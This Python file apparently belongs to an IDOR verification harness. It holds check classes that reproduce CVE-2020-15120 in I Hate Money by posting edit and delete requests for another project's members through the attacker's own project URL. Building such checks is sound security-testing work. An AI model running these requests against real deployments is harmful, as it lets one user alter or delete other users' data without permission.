"""I Hate Money. A "user" here is someone logged in to one project that they created."""

import base64

from idor_verifier.prove import Check
from idor_verifier.session import Session, require, unique


class User(Session):
    def sign_up(self, role):
        self.project, self.password = unique(role), unique("pw")
        self.post("/create", form=self.fill("/create", {
            "id": self.project, "name": self.project, "password": self.password,
            "contact_email": f"{role}@example.com"}))

    def members(self):
        login = base64.b64encode(f"{self.project}:{self.password}".encode()).decode()
        reply = self.get(f"/api/projects/{self.project}/members", {"Authorization": f"Basic {login}"})
        require(reply.status == 200, f"could not read own members: HTTP {reply.status}")
        return {m["id"]: (m["name"], m["weight"], "active" if m["activated"] else "inactive")
                for m in reply.json()}

    def member_form(self, name=""):
        return self.fill(f"/{self.project}/members/add", {"name": name})


class Members(Check):
    def create(self, user):
        name = unique("member")
        user.post(f"/{user.project}/members/add", form=user.member_form(name))
        return next(id for id, member in user.members().items() if member[0] == name)

    def read(self, user):
        return user.members()


class EditMember(Members):
    """Edit a member of another project (CVE-2020-15120)"""
    covers = ("ihatemoney/models.py:Person.PersonQuery.get",)

    def act(self, user, id):
        user.post(f"/{user.project}/members/{id}/edit", form={**user.member_form(unique("edited")), "weight": "2"})


class DeleteMember(Members):
    """Delete a member of another project (CVE-2020-15120)"""
    covers = ("ihatemoney/models.py:Person.PersonQuery.get",)

    def act(self, user, id):
        user.post(f"/{user.project}/members/{id}/delete", form=user.member_form())


CHECKS = [EditMember, DeleteMember]
